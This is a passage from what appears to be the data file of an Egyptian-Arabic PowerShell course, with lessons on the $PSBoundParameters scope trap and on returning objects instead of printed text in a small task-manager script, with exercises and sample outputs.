| [[$PSBoundParameters]] | parameters **الدالة** اللي اتكتبت في نداها، مش بتوع السكربت |
| [[$PSCmdlet]] | الدالة لو عليها [[CmdletBinding]]، وإلا بتاع السكربت |
| [[$MyInvocation]] | معلومات نداء **الدالة**: اسمها والسطر اللي اتنادت منه |
| [[$args]] | الزيادة اللي اتبعتت **للدالة** |
| [[$_]] | العنصر الحالي في الـ pipeline الحالي |

**تلات حلول للمشكلة:**

1. احسب في مستوى السكربت وخزّن (اللي عملناه):
~~~powershell
$DueSet = $PSBoundParameters.ContainsKey('Due')
~~~

2. مرّر الـ parameter للدالة صراحة:
~~~powershell
function Add-Task { param([datetime]$Due, [bool]$DueSet) ... }
~~~
أنضف وأسهل في الاختبار، بس أطول.

3. اقرا متغير السكربت صراحة:
~~~powershell
$script:PSBoundParameters   # مش بتشتغل: PSBoundParameters مش متغير سكربت عادي
~~~
دي **مش** حل، ذكرناها عشان متجربهاش.

**بديل من غير [[$PSBoundParameters]] خالص:** خلي القيمة الافتراضية مميزة.

~~~powershell
param([datetime]$Due = [datetime]::MinValue)
...
if ($Due -ne [datetime]::MinValue) { ... }
~~~

شغالة، بس [[$PSBoundParameters]] أوضح في النية.`,
            when: "أي مرة تحتاج تعرف «اليوزر كتب الـ parameter ده ولا دي القيمة الافتراضية؟».",
            mistakes: R`تستخدم [[$PSBoundParameters]] جوه دالة وتتوقعها تشوف parameters السكربت.

وتعدّل متغير جوه دالة وتتوقع التغيير يبان بره.

وتستخدم [[if ($x)]] بدل [[ContainsKey]] مع parameter نوعه [[int]] أو [[bool]]: لو متبعتش قيمته صفر أو [[False]]، ولو اليوزر بعت [[-Age 0]] صريح برضه صفر، فالشرط مش هيفرّق بينهم (تالت تمرين). أما [[[datetime]$Due]] اللي متبعتش فقيمته [[$null]]؛ جرّبناها في 7 و 5.1 و [[if ($Due)]] طلعت [[False]]، فهنا الشرط شغال بس [[ContainsKey]] أوضح في النية.`
          },
          teach: R`## الفكرة

فخ تاني من التجربة الحقيقية، ومبيرميش error — بيدّيك نتيجة غلط في صمت.

الناتج من تشغيل حقيقي على ويندوز 11 / PowerShell 7.7.

---

## ١. الأعراض

~~~powershell
.\task.ps1 add "اكتب التقرير" -Tag work -Due 2026-11-05
~~~

~~~text الناتج (قبل الإصلاح، PowerShell 7.7، اتشغّل فعلًا)
id      : 1
text    : اكتب التقرير
tag     : work
due     : 
done    : False
created : 2026-12-23T21:11:23.3147419+02:00
~~~

[[tag]] اتحفظ. [[due]] **فاضي**، برغم إننا بعتنا [[-Due 2026-11-05]].

ومفيش ولا رسالة خطأ.

---

## ٢. الكود المتّهم

~~~powershell
function Add-Task {
    ...
    due = if ($PSBoundParameters.ContainsKey('Due')) { $Due.ToString('yyyy-MM-dd') } else { $null }
    ...
}
~~~

[[$PSBoundParameters]] قاموس فيه الـ parameters **اللي اليوزر كتبها فعلًا** (مش اللي أخدت قيمتها الافتراضية). و [[.ContainsKey('Due')]] بتسأل «اليوزر كتب [[-Due]]؟».

المنطق سليم. المشكلة في **فين** الكود مكتوب.

---

## ٣. نثبت المشكلة بأصغر مثال

~~~powershell
param([string]$Name, [int]$Age)

function Show-Inner {
    "داخل الدالة: " + ($PSBoundParameters.Keys -join ',') + " (عدد=" + $PSBoundParameters.Count + ")"
}

"مستوى السكربت: " + ($PSBoundParameters.Keys -join ',') + " (عدد=" + $PSBoundParameters.Count + ")"
Show-Inner
~~~

| الحتة | معناها |
|---|---|
| [[.Keys]] | أسامي الـ parameters اللي اتبعتت |
| [[-join ',']] | حوّل القايمة لنص بفواصل |
| [[.Count]] | عددهم، يعني كام parameter اتبعت فعلًا |

~~~powershell
.\scope-demo.ps1 -Name Ali -Age 30
~~~

~~~text الناتج (اتشغّل فعلًا)
مستوى السكربت: Name,Age (عدد=2)
داخل الدالة:  (عدد=0)
~~~

### النتيجة

| المكان | [[$PSBoundParameters]] |
|---|---|
| مستوى السكربت | [[Name, Age]] — اتنين |
| جوه [[Show-Inner]] | **فاضي** — صفر |

**[[$PSBoundParameters]] مش متغير عام.** كل نطاق عنده نسخته، وفيها الـ parameters بتاعته **هو**. ودالة ملهاش [[param()]] = قاموس فاضي = [[ContainsKey]] دايمًا [[False]].

---

## ٤. الحل

نحسبها **مرة واحدة في مستوى السكربت**، قبل أي دالة:

~~~powershell
$ErrorActionPreference = 'Stop'
$DueSet = $PSBoundParameters.ContainsKey('Due')
~~~

وجوه الدالة:

~~~powershell
due = if ($DueSet) { $Due.ToString('yyyy-MM-dd') } else { $null }
~~~

### نجرّب تاني

~~~text الناتج بعد الإصلاح (PowerShell 7.7، اتشغّل فعلًا)
id text         tag  due         done
-- ----         ---  ---         ----
 1 اكتب التقرير work 2026-11-05 False
 2 اشتري لبن    home            False
 3 راجع الـ PR  work            False
~~~

[[due]] اتحفظ للمهمة الأولى، وفاضي للتانية والتالتة اللي مبعتناش ليهم تاريخ. تمام.

---

## ٥. طب ليه [[$Text]] و [[$Tag]] شغالين جوه الدالة؟

~~~powershell
function Add-Task {
    ...
    text = $Text          # ← دي شغالة!
    tag  = if ($Tag) { $Tag } else { 'general' }
    ...
}
~~~

مش متناقض مع اللي فات؟ لأ. **الدالة بتشوف متغيرات اللي ناداها.** [[$Text]] متغير عادي في نطاق السكربت، والدالة بتقراه.

[[$PSBoundParameters]] مختلف لأنه **متغير تلقائي** بيتعمل من جديد في كل نطاق، فنسخة الدالة بتغطّي نسخة السكربت.

### القراية شغالة، الكتابة لأ

~~~powershell
$n = 1
function Bump { $n = $n + 1; "جوه: $n" }
Bump
"بره: $n"
~~~

~~~text الناتج (اتشغّل فعلًا)
جوه: 2
بره: 1
~~~

| العملية | النتيجة |
|---|---|
| الدالة **تقرا** [[$n]] | شافت 1 ✔ |
| الدالة **تكتب** [[$n]] | عملت نسخة محلية؛ الأصل فضل 1 |

ولو عايز تغيّر الأصل فعلًا:

~~~powershell
function Bump { $script:n = $n + 1 }
~~~

---

## ٦. متغيرات تانية بتتغير حسب النطاق

| المتغير | جوه الدالة معناه |
|---|---|
| [[$PSBoundParameters]] | parameters **الدالة** اللي اتكتبت في نداها، مش بتوع السكربت |
| [[$MyInvocation]] | معلومات نداء **الدالة**: اسمها والسطر اللي اتنادت منه |
| [[$args]] | الزيادة اللي راحت **للدالة** |
| [[$PSCmdlet]] | بتاع الدالة لو عليها [[CmdletBinding]] |
| [[$_]] | العنصر الحالي في الـ pipeline **الحالي** |

لو محتاج أي واحد منهم من مستوى أعلى، خزّنه في متغير عادي الأول.

---

## ٧. بديل من غير [[$PSBoundParameters]]

~~~powershell
param([datetime]$Due = [datetime]::MinValue)
...
if ($Due -ne [datetime]::MinValue) { ... }
~~~

قيمة افتراضية **مميزة** تعرف منها إن اليوزر مكتبش حاجة. شغالة، بس [[$PSBoundParameters]] أوضح.

### واللي **مينفعش**

~~~powershell
if ($Due) { ... }
~~~

التاريخ الفاضي في PowerShell هو [[01/01/0001 00:00:00]]، ودي **مش** [[$null]]، فقيمتها [[True]] في الشرط. يعني الشرط هيعدّي دايمًا والعكس هيحصل: كل المهام هتتحفظ بتاريخ [[0001-01-01]].

---

## الخلاصة

- [[$PSBoundParameters]] **لكل نطاق لوحده**. جوه دالة ملهاش parameters هو فاضي.
- الحل: احسبه في مستوى السكربت وخزّنه ([[$DueSet = ...]]).
- الدالة **بتقرا** متغيرات اللي ناداها، بس لما **تكتب** بتعمل نسخة محلية. [[$script:x]] بتغيّر الأصل.
- نفس القاعدة على [[$MyInvocation]] و [[$args]] و [[$PSCmdlet]].
- [[if ($Due)]] مش بديل: التاريخ الفاضي قيمته [[True]].
- الأخطاء الصامتة أغلى من اللي بترمي رسالة. لما حاجة متتحفظش، شك في النطاق.`,
          lines: [
            R`parameters السكربت: نص ورقم. اللي اليوزر هيكتبه منهم فعلًا (زي [[-Name Ali -Age 30]]) هو بس اللي هيظهر في [[$PSBoundParameters]] على مستوى السكربت؛ القيم الافتراضية مش بتظهر فيه.`,
            R`دالة من غير [[param]] خالص، وظيفتها الوحيدة إنها تطبع [[$PSBoundParameters]] زي ما هي شايفاه من جوه. ده بالظبط اللي كان حاصل في [[Add-Task]].`,
            R`[[.Keys]] أسامي الـ parameters اللي اتبعتت، و [[-join ',']] بيلزقهم في نص واحد بفاصلة، و [[.Count]] عددهم. الجمع بـ [[+]] شغال لأن أول حاجة نص، فالباقي بيتحوّل لنص. ولأن [[$PSBoundParameters]] جوه الدالة بتاع الدالة نفسها، بيطلع فاضي وعدده صفر حتى لو السكربت استقبل الاتنين.`,
            R`قفلة [[Show-Inner]].`,
            R`نفس السطر بالظبط بس على مستوى السكربت، فـ [[$PSBoundParameters]] هنا بتاع السكربت وفيه [[Name,Age]] لو بعتهم. نفس الاسم، وقيمة مختلفة حسب المكان اللي اتكتب فيه.`,
            R`بننادي الدالة بعد سطر السكربت عشان السطرين يطلعوا تحت بعض ونقارن: [[(عدد=2)]] فوق و [[(عدد=0)]] تحت. ده الدليل إن الحل إننا نحسب [[$DueSet]] برّه الدالة.`
          ]
        },

        {
          cmd: "مشروع ٢ — رجّع objects مش نصوص",
          pre: ["ps/مشروع ٢ — فخ النطاق", "ps/Where-Object", "ps/Group-Object", "ps/Write-Host والـ output"],
          ref: [
            { t: "Microsoft Learn: Group-Object", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/group-object" },
            { t: "Microsoft Learn: Export-Csv", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/export-csv" },
            { t: "Microsoft Learn: Get-Member", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/get-member" },
            { t: "Microsoft Learn: Update-TypeData", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.utility/update-typedata" },
            { t: "Microsoft Learn: about_Calculated_Properties", url: "https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_calculated_properties" },
          ],
          title: "الفرق اللي بيخلي أداتك تتركّب على أي حاجة",
          learn: R`تخلي أداتك ترجّع بيانات تتفلتر وتترتّب، مش نص مطبوع.`,
          out: R`ناتج أداتك يشتغل مع [[Where-Object]] و [[Export-Csv]].`,
          use: {
            prog: R`ده الفرق بين API بيرجّع JSON وAPI بيرجّع HTML. الأول بيتبني عليه، والتاني بيتقرا بس.`,
            net: R`تقارير السيرفرات بتتجمّع وتتفلتر؛ نص مطبوع معناه regex، وobjects معناها سطر واحد.`,
            cs: R`فصل البيانات عن عرضها: الـ model مقابل الـ view، في ٣٠ سطر.`,
          },
          desc: R`دي أهم فكرة في PowerShell كله، وهي اللي بتفرق أداة بتتستخدم مرة وأداة بتتركّب على غيرها.

**الأداة بتاعتك لازم ترجّع objects، مش نصوص مطبوعة.**

لو كتبت [[Write-Host "#$($t.id) $($t.text)"]]، اللي بيشوفه اليوزر نص ملوّن، وخلاص. مش هيقدر يفلتره ولا يصدّره ولا يعدّه.

لو رجّعت الـ object نفسه، كل أدوات PowerShell بتشتغل عليه مجانًا:
[[.\task.ps1 list | Where-Object tag -eq work]]
[[.\task.ps1 list | Group-Object tag]]
[[.\task.ps1 list | Export-Csv tasks.csv]]
[[.\task.ps1 list | Format-Table id, text]]

**الفرق في الكود سطر واحد:** [[$tasks]] بدل [[Write-Host $tasks]].

و [[Get-Task]] بتبني الفلترة بالتدريج:
[[if ($Tag) { $tasks = @($tasks | Where-Object tag -eq $Tag) }]]
[[if ($Open) { $tasks = @($tasks | Where-Object { -not $_.done }) }]]

كل فلتر بيتطبق لو اليوزر طلبه. و [[@( )]] حوالين كل واحد (لنفس فخ العنصر الواحد).

وفي الآخر [[Sort-Object done, id]]: بيرتب بعمودين — اللي لسه مخلصش الأول، وبعدين بالرقم.

**والعرض؟** سيبه لليوزر. [[Format-Table]] و [[Format-List]] شغلهم كده، وأداتك مش لازم تعرف حاجة عنه.`,
          example: R`function Get-Task {
    $tasks = Read-Store
    if ($Tag)  { $tasks = @($tasks | Where-Object tag -eq $Tag) }
    if ($Open) { $tasks = @($tasks | Where-Object { -not $_.done }) }
    $tasks | Sort-Object done, id
}`,
          flag: "script",
          try: R`بعد ما تضيف كام مهمة، جرّب التلاتة دول: [[.\task.ps1 list | Where-Object tag -eq work]]، و [[.\task.ps1 list | Group-Object tag]]، و [[.\task.ps1 list | Export-Csv t.csv]] (في 5.1 زوّد [[-NoTypeInformation]]). التلاتة شغالين من غير ما تكتب حرف زيادة في الأداة.`,
          practice: [
            { lvl: 'سريع', t: R`[[.\task.ps1 list | Get-Member -MemberType NoteProperty]].`, done: R`فوق [[TypeName: System.Management.Automation.PSCustomObject]]، وتحته سطر [[NoteProperty]] لكل حقل: [[created]] و [[done]] و [[due]] و [[id]] و [[tag]] و [[text]].`, sol: R`~~~powershell
.\task.ps1 add 'اكتب التقرير' -Tag work -Due 2026-11-05 | Out-Null
.\task.ps1 list | Get-Member -MemberType NoteProperty
~~~

~~~text الناتج (PowerShell 7.7)
   TypeName: System.Management.Automation.PSCustomObject

Name    MemberType   Definition
----    ----------   ----------
created NoteProperty datetime created=12/23/2026 9:11:11 PM
done    NoteProperty bool done=False
due     NoteProperty string due=2026-11-05
id      NoteProperty long id=1
tag     NoteProperty string tag=work
text    NoteProperty string text=اكتب التقرير
~~~

**كل حقل في الـ JSON بقى [[NoteProperty]]** على object من نوع [[PSCustomObject]]، وكل واحد ليه نوع: [[done]] بقى [[bool]] حقيقي مش النص [[false]]، و [[id]] رقم. عشان كده [[Where-Object done]] و [[Sort-Object id]] بيشتغلوا صح من غير تحويل.

**[[created]] نوعه [[datetime]]** مش نص، لأن [[ConvertFrom-Json]] في 7 بيشوف النص بصيغة ISO فبيحوّله تاريخ لوحده. و [[due]] فضل نص لأن [[yyyy-MM-dd]] من غير ساعة مش بيتحوّل.

**في 5.1** (بعد تصليحات 5.1 من تمرين خطوة التخزين) فيه فرقين:

~~~text الناتج (PowerShell 5.1)
Name    MemberType   Definition
----    ----------   ----------
created NoteProperty string created=2026-12-23T21:25:06.9196521+02:00
done    NoteProperty bool done=False
due     NoteProperty string due=2026-11-05
id      NoteProperty int id=1
tag     NoteProperty string tag=work
text    NoteProperty string text=اكتب التقرير
~~~

[[created]] فضل **نص** (5.1 مبيحوّلش التواريخ)، و [[id]] بقى [[int]] بدل [[long]]. فلو كتبت كود بيقارن [[created]] كتاريخ، حوّله بنفسك بـ [[[datetime]$_.created]] عشان يشتغل في الاتنين.` },
            { lvl: 'تطبيق', t: R`طلّع المهام المتأخرة من غير ما تعدّل الأداة: [[.\task.ps1 list -Open | Where-Object { $_.due -and [datetime]$_.due -lt (Get-Date).Date }]].`, done: R`مهمة [[-Due]] بتاعها امبارح بتطلع، ومهمة من غير تاريخ ومهمة تاريخها بكرة لأ، ومهمة متأخرة بس خلصانة مبتطلعش بسبب [[-Open]].`, sol: R`~~~powershell
$y = (Get-Date).AddDays(-1).ToString('yyyy-MM-dd')
$t = (Get-Date).AddDays(1).ToString('yyyy-MM-dd')
.\task.ps1 add 'متأخرة' -Due $y | Out-Null
.\task.ps1 add 'من غير تاريخ' | Out-Null
.\task.ps1 add 'بكرة' -Due $t | Out-Null
.\task.ps1 add 'متأخرة بس خلصانة' -Due $y | Out-Null
.\task.ps1 done -Id 4 | Out-Null
.\task.ps1 list -Open | Where-Object { $_.due -and [datetime]$_.due -lt (Get-Date).Date } |
    Format-Table id, text, due, done -AutoSize
~~~

~~~text الناتج (PowerShell 7.7 و 5.1 نفس الناتج، اتشغّل يوم 2026-12-23)
id text   due         done
-- ----   ---         ----
 1 متأخرة 2026-12-22 False
~~~

**طلعت مهمة واحدة بس** من الأربعة، وكل واحدة اتشالت بسبب:

| المهمة | اتشالت بسبب |
|---|---|
| من غير تاريخ | [[$_.due]] قيمته [[$null]] فـ [[False]]، و [[-and]] وقفت قبل ما تحاول تحوّل [[$null]] لتاريخ |
| بكرة | التاريخ مش أصغر من النهارده |
| متأخرة بس خلصانة | [[-Open]] شالها قبل ما توصل للـ [[Where-Object]] |

**[[(Get-Date).Date]]** هي النهارده الساعة ١٢ بالليل. جرّبنا تاريخ النهارده: [[[datetime]$d -lt (Get-Date)]] طلعت [[True]]، و [[[datetime]$d -lt (Get-Date).Date]] طلعت [[False]]. لو قارنت بـ [[Get-Date]] من غير [[.Date]]، مهمة ميعادها النهارده هتتحسب متأخرة لأن [[2026-12-23]] من غير ساعة = بداية اليوم، وده أصغر من «دلوقتي».

**وماعدّلناش ولا سطر في الأداة:** دي ميزة إن [[list]] بيرجّع objects، فأي شرط جديد يتكتب برّه.` },
            { lvl: 'تحدي', t: R`خلي [[list]] يعرض [[id]] و [[text]] و [[done]] بس افتراضيًا: [[Update-TypeData -TypeName Task -DefaultDisplayPropertySet id, text, done]]، وجوه [[Get-Task]] ضيف النوع لكل object راجع من JSON بـ [[$_.PSObject.TypeNames.Insert(0, 'Task')]].`, done: R`[[.\task.ps1 list]] بيعرض ٣ أعمدة بس، و [[list | Select-Object *]] لسه بيطلّع الستة، و [[list | Export-Csv t.csv]] فيه الأعمدة الستة كلها. والعرض اتغيّر من غير ما الداتا تتغيّر.`, sol: R`التعديل في [[task.ps1]] سطرين: [[Update-TypeData]] بعد [[$DueSet]]، و [[Get-Task]] بتحط اسم النوع على كل object قبل ما ترجّعه.

~~~powershell
$DueSet = $PSBoundParameters.ContainsKey('Due')
Update-TypeData -TypeName Task -DefaultDisplayPropertySet id, text, done -Force

function Get-Task {
    $tasks = Read-Store
    if ($Tag)  { $tasks = @($tasks | Where-Object tag -eq $Tag) }
    if ($Open) { $tasks = @($tasks | Where-Object { -not $_.done }) }
    $tasks | Sort-Object done, id | ForEach-Object { $_.PSObject.TypeNames.Insert(0, 'Task'); $_ }
}
~~~

~~~powershell
.\task.ps1 add 'اكتب التقرير' -Tag work -Due 2026-11-05 | Out-Null
.\task.ps1 add 'اشتري لبن' -Tag home | Out-Null
.\task.ps1 list
.\task.ps1 list | Select-Object * | Format-Table -AutoSize
.\task.ps1 list | Export-Csv t.csv -Encoding utf8
(Get-Content t.csv -Encoding utf8)[0]
~~~

~~~text الناتج (PowerShell 7.7)
id text          done
-- ----          ----
 1 اكتب التقرير False
 2 اشتري لبن    False

id text         tag  due         done created
-- ----         ---  ---         ---- -------
 1 اكتب التقرير work 2026-11-05 False 12/23/2026 9:29:24 PM
 2 اشتري لبن    home            False 12/23/2026 9:29:24 PM

"id","text","tag","due","done","created"
~~~

**[[list]] عرض ٣ أعمدة**، و [[Select-Object *]] لسه طلّع الستة، والـ CSV فيه الستة. يعني **العرض** اتغيّر بس، والـ object نفسه فيه كل حاجة.

**إزاي؟** PowerShell لما يجي يعرض object بيبص على أول اسم في [[PSObject.TypeNames]]. إحنا حطينا [[Task]] في الأول بـ [[Insert(0, ...)]]، و [[Update-TypeData]] قال لـ PowerShell «النوع [[Task]] اعرض منه [[id]] و [[text]] و [[done]] بس لو محدش طلب أعمدة». أي أمر بيطلب أعمدة بنفسه ([[Select-Object *]] و [[Export-Csv]] و [[Format-Table id, tag]]) بيتجاهل الإعداد ده.

**[[-Force]]** لازمة: [[Update-TypeData]] بيتسجّل في الجلسة كلها، فتاني مرة تشغّل الأداة في نفس النافذة من غير [[-Force]] بيرمي إن النوع متسجّل أصلًا. جرّبناها مرتين ورا بعض من غير [[-Force]] في 7 و 5.1:

~~~text الناتج (PowerShell 7.7 و 5.1، تاني نداء)
Error in TypeData "Task": The member DefaultDisplayPropertySet is already present.
~~~

**في 5.1** نفس الأعمدة التلاتة ونفس الستة، والفرق إن [[created]] بيظهر بالنص اللي في الملف ([[2026-12-23T21:29:28.2995038+02:00]]) لأنه مبيتحوّلش تاريخ. وفي 5.1 زوّد [[-NoTypeInformation]] على [[Export-Csv]]، وإلا أول سطر في الملف هيبقى [[#TYPE ...]] مش أسماء الأعمدة.` },
          ],
          sol: R`~~~text الناتج (PowerShell 7.7، تلات مهام وواحدة منهم خلصانة، اتشغّل فعلًا)
PS> .\task.ps1 list | Where-Object tag -eq work | Select-Object -ExpandProperty text
اكتب التقرير
راجع الـ PR

PS> .\task.ps1 list | Group-Object tag | Select-Object Name, Count

Name Count
---- -----
home     1
work     2

PS> .\task.ps1 list | Export-Csv t.csv -Encoding utf8
PS> Get-Content t.csv -Encoding utf8
"id","text","tag","due","done","created"
"1","اكتب التقرير","work","2026-11-05","False","12/23/2026 9:21:28 PM"
"3","راجع الـ PR","work",,"False","12/23/2026 9:21:28 PM"
"2","اشتري لبن","home",,"True","12/23/2026 9:21:28 PM"
~~~

لو كتبت [[-NoTypeInformation]] في 7.7 بيطلع تحذير قبل الناتج (جرّبناها):

~~~text الناتج (PowerShell 7.7)
WARNING: Parameter 'NoTypeInformation' is obsolete. This parameter is obsolete and has no effect. The default behavior is to not include type information. Use -IncludeTypeInformation to include type information.
~~~

وفي 5.1 العكس: من غيره أول سطر في الملف بيبقى [[#TYPE System.Management.Automation.PSCustomObject]]، فهناك لازم تكتبه.

**التلاتة اشتغلوا، وإحنا مكتبناش ولا سطر عن الفلترة ولا التجميع ولا الـ CSV.** دي كلها جت مجانًا لأن الأداة بترجّع objects.

ولاحظ [[created]] في الـ CSV: طلع [[12/23/2026 9:21:28 PM]] مش الصيغة اللي خزّناها. السبب إن [[ConvertFrom-Json]] شاف النص بصيغة ISO فحوّله لـ [[datetime]] حقيقي، و [[Export-Csv]] بيعرضه بصيغة الجهاز. لو عايزه يفضل نص، خزّنه بصيغة مش ISO أو حوّله بإيدك عند العرض. (في 5.1 [[ConvertFrom-Json]] مبيحوّلش، فالعمود بيطلع بالنص اللي في الملف زي [[2026-12-23T21:25:26.8135223+02:00]].)`,
          deep: {
            why: R`ده الفرق بين PowerShell و bash. في bash كل حاجة نص، فأي أداة محتاجة [[awk]] و [[cut]] عشان حد تاني يستخدمها. في PowerShell الأدوات بتتكلم objects، فأي أداة بترجّع objects بتتركّب مع الـ ٦١ cmdlet اللي في الموديول الأساسي من غير شغل زيادة.`,
            how: R`**الفرق في الكود:**

~~~powershell
# نصوص: بتموت عند الشاشة
foreach ($t in $tasks) { Write-Host "#$($t.id) $($t.text)" }

# objects: بتكمّل
$tasks
~~~

**الحاجات اللي بتيجي مجانًا لما ترجّع objects:**

| تكتب | بتاخد |
|---|---|
| [[\| Where-Object tag -eq work]] | فلترة |
| [[\| Sort-Object due]] | ترتيب |
| [[\| Group-Object tag]] | تجميع وعدّ |
| [[\| Measure-Object]] | إحصاء |
| [[\| Select-Object -First 5]] | أول ٥ |
| [[\| Export-Csv]] / [[ConvertTo-Json]] | تصدير |
| [[\| Format-Table id, text]] | عرض زي ما تحب |
| [[\| Out-GridView]] | جدول تفاعلي |

**ثلات قواعد:**

1. **[[Write-Host]] للرسايل بس** (تم، فشل، تحذير). مش للبيانات.
2. **[[Write-Output]] أو المتغير لوحده** للبيانات.
3. **متنسّقش جوه الأداة.** [[Format-Table]] بيحوّل الـ objects لحاجة مش قابلة للمعالجة، فلو حطيتها جوه الأداة بتقفل الباب على اللي بعدك.

~~~powershell
# غلط: الأداة بتنسّق
function Get-Task { ... ; $tasks | Format-Table }

# صح: اليوزر بينسّق
.\task.ps1 list | Format-Table id, text
~~~

**[[Where-Object]] بشكلين:**

~~~powershell
Where-Object tag -eq $Tag              # الشكل المختصر: خاصية، عامل، قيمة
Where-Object { -not $_.done }          # الشكل الكامل: script block
~~~

المختصر أوضح للمقارنة البسيطة، والكامل لازم لما الشرط فيه عملية (زي [[-not]]).

**[[Sort-Object done, id]]:** بيرتب بعمودين بالترتيب. [[$false]] قبل [[$true]]، فاللي لسه مخلصش بيطلع الأول.

**فخ التواريخ مع [[ConvertFrom-Json]]:** بيحوّل أي نص شكله ISO 8601 لـ [[datetime]] تلقائيًا. ده كويس للمقارنة ([[$t.created -gt (Get-Date).AddDays(-7)]]) ومزعج لو كنت عايزه نص.`,
            when: "كل أداة تكتبها. القاعدة دي ملهاش استثناء تقريبًا.",
            mistakes: R`[[Write-Host]] للبيانات. الناتج بيموت على الشاشة؛ حتى [[$x = .\tool.ps1]] مش هتمسكه.

و [[Format-Table]] جوه الأداة: بعدها الـ pipeline بيشوف كائنات تنسيق مش بياناتك.

وترجّع نص منسّق زي [["#1 اكتب التقرير"]] وتفتكر إنك سهّلت. انت صعّبت: اللي بعدك هيحتاج regex.`
          },
          teach: R`## الفكرة

**أهم قاعدة في PowerShell:** أداتك بترجّع **objects** مش نصوص. سطر واحد في الكود، وبيفتح عشر حاجات مجانية.

الناتج من تشغيل حقيقي على ويندوز 11 / PowerShell 7.7 بتلات مهام.

---

## ١. [[Get-Task]]

~~~powershell
function Get-Task {
    $tasks = Read-Store
    if ($Tag)  { $tasks = @($tasks | Where-Object tag -eq $Tag) }
    if ($Open) { $tasks = @($tasks | Where-Object { -not $_.done }) }
    $tasks | Sort-Object done, id
}
~~~

### سطر سطر

**[[$tasks = Read-Store]]** — هات الكل.

**[[if ($Tag) { ... }]]** — فلتر بالتاج **لو** اليوزر طلب. النص الفاضي قيمته [[False]]، فالشرط معناه «لو اتكتب تاج».

**[[Where-Object tag -eq $Tag]]** — الشكل المختصر: خاصية، عامل، قيمة. من غير [[{ }]] ولا [[$_]].

**[[if ($Open) { ... }]]** — فلتر تاني فوق الأول. الفلاتر بتتراكم.

**[[Where-Object { -not $_.done }]]** — هنا الشكل **الكامل** لازم، لأن فيه عملية ([[-not]]) مش مجرد مقارنة.

**[[@( )]] حوالين كل فلتر** — نفس فخ العنصر الواحد من الخطوة ٢.

**[[$tasks | Sort-Object done, id]]** — رتّب بعمودين: [[done]] الأول ([[$false]] قبل [[$true]]، يعني اللي لسه مخلصش فوق)، وبعدين [[id]].

### والسطر الأهم هو اللي **مش** موجود

مفيش [[Write-Host]]. مفيش [[Format-Table]]. الدالة بترمي الـ objects في الـ pipeline وخلاص.

---

## ٢. العرض الافتراضي

~~~powershell
.\task.ps1 list | Format-Table -AutoSize id, text, tag, due, done
~~~

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
id text         tag  due         done
-- ----         ---  ---         ----
 1 اكتب التقرير work 2026-11-05 False
 2 اشتري لبن    home            False
 3 راجع الـ PR  work            False
~~~

لاحظ إن **اليوزر** هو اللي اختار [[Format-Table]] والأعمدة. الأداة مش عارفة حاجة عن ده.

---

## ٣. المكسب: تلات حاجات مجانية

### فلترة

~~~powershell
.\task.ps1 list | Where-Object tag -eq work | Select-Object -ExpandProperty text
~~~

~~~text الناتج (اتشغّل فعلًا)
اكتب التقرير
راجع الـ PR
~~~

### تجميع وعدّ

~~~powershell
.\task.ps1 list | Group-Object tag | Select-Object Name, Count
~~~

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
Name Count
---- -----
home     1
work     2
~~~

في 5.1 نفس الأرقام بس [[work]] طلعت الأول: 7 بيرتّب المجموعات بالاسم، و 5.1 بيسيبها بترتيب أول ظهور. لو الترتيب مهم، زوّد [[| Sort-Object Name]].

### تصدير

~~~powershell
.\task.ps1 list | Export-Csv t.csv -Encoding utf8
Get-Content t.csv -Encoding utf8
~~~

~~~text الناتج (PowerShell 7.7، بعد ما خلّصنا المهمة ٢، اتشغّل فعلًا)
"id","text","tag","due","done","created"
"1","اكتب التقرير","work","2026-11-05","False","12/23/2026 9:21:28 PM"
"3","راجع الـ PR","work",,"False","12/23/2026 9:21:28 PM"
"2","اشتري لبن","home",,"True","12/23/2026 9:21:28 PM"
~~~

> في 5.1 زوّد [[-NoTypeInformation]]، وإلا أول سطر بيبقى [[#TYPE System.Management.Automation.PSCustomObject]]. وفي 7.7 متكتبوش: بقى obsolete وبيطلّع WARNING.

**مكتبناش حرف واحد عن الفلترة ولا التجميع ولا الـ CSV.** الأعمدة طلعت صح لأن الأداة بترجّع [[[pscustomobject]]].

---

## ٤. لو كنا كتبنا نصوص

~~~powershell
# النسخة الوحشة
foreach ($t in $tasks) { Write-Host "#$($t.id) $($t.text) [$($t.tag)]" }
~~~

~~~text الناتج (اتشغّل فعلًا)
#1 اكتب التقرير [work]
#2 اشتري لبن [home]
#3 راجع الـ PR [work]
~~~

يبان أحلى في الشاشة. وبعدين؟

~~~powershell
.\task.ps1 list | Where-Object tag -eq work
~~~

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
#1 اكتب التقرير [work]
#2 اشتري لبن [home]
#3 راجع الـ PR [work]
~~~

**التلاتة طلعوا، ومنهم [[home]]!** الفلتر مفلترش حاجة: [[Write-Host]] بيكتب على الشاشة مباشرة وهو شغال، ومش بيحط حاجة في الـ pipeline، فـ [[Where-Object]] مستلمش ولا عنصر، واللي شايفه ده طباعة الأداة نفسها. وحتى ده مش هيشتغل:

~~~powershell
$x = .\task.ps1 list
$x.Count
~~~

~~~text الناتج (PowerShell 7.7، اتشغّل فعلًا)
#1 اكتب التقرير [work]
#2 اشتري لبن [home]
#3 راجع الـ PR [work]
0
~~~

السطور اتطبعت على الشاشة، والمتغير فاضي.

ولو كنا استخدمنا [[Write-Output]] للنصوص، كان هيوصل نص، واللي عايز يفلتر هيحتاج regex على [[[work]]].

---

## ٥. القواعد التلاتة

| | استخدم | لإيه |
|---|---|---|
| **بيانات** | [[$obj]] أو [[Write-Output]] | اللي الأداة بترجّعه |
| **رسايل** | [[Write-Host]] | «تم» و «اتلغى» |
| **تحذير** | [[Write-Warning]] | مشكلة مش موقفة |
| **خطأ** | [[Write-Error]] / [[throw]] | مشكلة موقفة |
| **تفاصيل** | [[Write-Verbose]] | تظهر بـ [[-Verbose]] بس |

**والقاعدة الذهبية: متنسّقش جوه الأداة.**

~~~powershell
# غلط
function Get-Task { ...; $tasks | Format-Table }

# صح
function Get-Task { ...; $tasks }
~~~

[[Format-Table]] بيحوّل الـ objects لكائنات تنسيق داخلية. أي [[Where-Object]] بعدها مش هيلاقي خصائصك.

---
